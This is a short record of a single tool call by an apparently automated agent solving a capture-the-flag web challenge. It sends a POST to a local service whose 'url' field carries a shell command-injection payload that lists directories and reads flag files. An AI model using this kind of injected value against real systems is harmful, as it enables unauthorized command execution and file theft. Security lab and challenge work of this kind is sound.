# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"利用 stdout 回显读取当前目录、根目录与 flag 候选文件","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"url":"http://127.0.0.1:5003/\";(pwd;ls -la;ls -la /;cat flag* /flag* /app/flag* 2\u003e/dev/null);echo \""},"method":"POST","save-packet":true,"timeout":25,"url":"http://127.0.0.1:5003/add_url","verbose":true},"identifier":"read_flag_via_stdout"}
```

